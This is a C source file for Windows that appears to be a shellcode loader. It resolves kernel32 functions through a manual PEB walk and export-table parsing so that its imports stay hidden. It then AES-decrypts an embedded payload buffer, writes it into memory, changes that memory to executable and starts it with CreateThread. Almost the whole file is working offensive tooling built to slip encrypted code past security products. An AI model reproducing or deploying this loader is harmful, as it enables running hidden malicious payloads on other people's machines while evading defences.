#include <stdio.h>
#include <Windows.h>
#include <winternl.h>
#include <bcrypt.h>
#include <ntstatus.h>
#include "bum.h"
#include "aes.h"

#pragma comment(lib, "bcrypt.lib")

BOOL IsStringEqual(IN LPCWSTR Str1, IN LPCWSTR Str2) {
    if (Str1 == NULL || Str2 == NULL)
        return FALSE;

    return CompareStringOrdinal(Str1, -1, Str2, -1, TRUE) == CSTR_EQUAL;
}

HMODULE CustomGetModuleHandle(IN LPCWSTR szModuleName) {
    PPEB pPeb = (PPEB)(__readgsqword(0x60));
    PPEB_LDR_DATA pLdr = (PPEB_LDR_DATA)(pPeb->Ldr);
    PLDR_DATA_TABLE_ENTRY pDte = (PLDR_DATA_TABLE_ENTRY)(pLdr->InMemoryOrderModuleList.Flink);

    while (pDte) {
        if (pDte->FullDllName.Length != 0) {
            wprintf(L"[+] %s \n", pDte->FullDllName.Buffer);
            if (IsStringEqual(pDte->FullDllName.Buffer, szModuleName)) {
                wprintf(L"[+] Dll Found: %s at 0x%p \n", pDte->FullDllName.Buffer, pDte->Reserved2[0]);
                return (HMODULE)pDte->Reserved2[0];
            }
        }
        else {
            break;
        }
        pDte = *(PLDR_DATA_TABLE_ENTRY*)(pDte);
    }
    return NULL;
}

FARPROC CustomGetProcAddress(IN HMODULE hModule, IN LPCSTR LpApiName) {
    PBYTE pBase = (PBYTE)hModule;

    PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)pBase;
    PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)(pBase + dosHeader->e_lfanew);
    IMAGE_OPTIONAL_HEADER optionHeader = ntHeaders->OptionalHeader;

    PIMAGE_EXPORT_DIRECTORY exportDirectory = (PIMAGE_EXPORT_DIRECTORY)(pBase + optionHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress);
    printf("Number of Functions: %d\n", exportDirectory->NumberOfFunctions);

    PDWORD FunctionNameArray = (PDWORD)(pBase + exportDirectory->AddressOfNames);
    PDWORD FunctionAddrressArray = (PDWORD)(pBase + exportDirectory->AddressOfFunctions);
    PWORD FunctionNameOrdinalsArray = (PWORD)(pBase + exportDirectory->AddressOfNameOrdinals);

    for (DWORD i = 0; i < exportDirectory->NumberOfFunctions; i++) {
        char* pFunctionName = (char*)(pBase + FunctionNameArray[i]);
        DWORD wFunctionOrdinal = FunctionNameOrdinalsArray[i];
        PVOID pFunctionAddress = (PVOID)(pBase + FunctionAddrressArray[wFunctionOrdinal]);
        if (strcmp(LpApiName, pFunctionName) == 0) {
            printf("[%d] Name: %s | Ordinal: %d | Address: 0x%p \n", i, pFunctionName, wFunctionOrdinal, pFunctionAddress);
            return pFunctionAddress;
        }
    }
    return NULL;
}

int main(int argc, char* argv[]) {
    myVirtualAllocEx pVirtualAllocEx = (myVirtualAllocEx)CustomGetProcAddress(CustomGetModuleHandle(L"kernel32.dll"), "VirtualAllocEx");
    myVirtualProtectEx pVirtualProtectEx = (myVirtualProtectEx)CustomGetProcAddress(CustomGetModuleHandle(L"kernel32.dll"), "VirtualProtectEx");
    myCreateThread pCreateThread = (myCreateThread)CustomGetProcAddress(CustomGetModuleHandle(L"kernel32.dll"), "CreateThread");

    printf("pVirtualAllocEx: 0x%p \n", pVirtualAllocEx);
    printf("pVirtualProtectEx: 0x%p \n", pVirtualProtectEx);
    printf("pCreateThread: 0x%p \n", pCreateThread);

    PBYTE pPlain = NULL;
    DWORD cbPlain = 0;

    if (!SimpleDecryption(buf, sizeof(buf), pKey, pIv, &pPlain, &cbPlain)) {
        return -1;
    }

    printf("[+] Decrypted %lu bytes at 0x%p\n", cbPlain, pPlain);

    LPVOID memwrote = pVirtualAllocEx(GetCurrentProcess(), NULL, cbPlain,
                                      MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!memwrote) {
        printf("[-] VirtualAllocEx failed\n");
        HeapFree(GetProcessHeap(), 0, pPlain);
        getchar();
        return EXIT_FAILURE;
    }
    printf("Wrote at 0x%p\n", memwrote);

    memcpy(memwrote, pPlain, cbPlain);

    printf("[+] First 16 bytes: ");
    PBYTE pCheck = (PBYTE)memwrote;
    for (int i = 0; i < 16 && i < (int)cbPlain; i++) {
        printf("%02X ", pCheck[i]);
    }
    printf("\n");

    HeapFree(GetProcessHeap(), 0, pPlain);

    DWORD dwOldProtection = 0;
    pVirtualProtectEx(GetCurrentProcess(), memwrote, cbPlain, PAGE_EXECUTE_READWRITE, &dwOldProtection);

    HANDLE hThread = pCreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)memwrote, NULL, 0, NULL);
    if (!hThread) {
        printf("[-] CreateThread failed: %lu\n", GetLastError());
        getchar();
        return EXIT_FAILURE;
    }
    getchar();
    printf("[+] Thread started: 0x%p\n", hThread);

    WaitForSingleObject(hThread, INFINITE);

    getchar();
    return EXIT_SUCCESS;
}
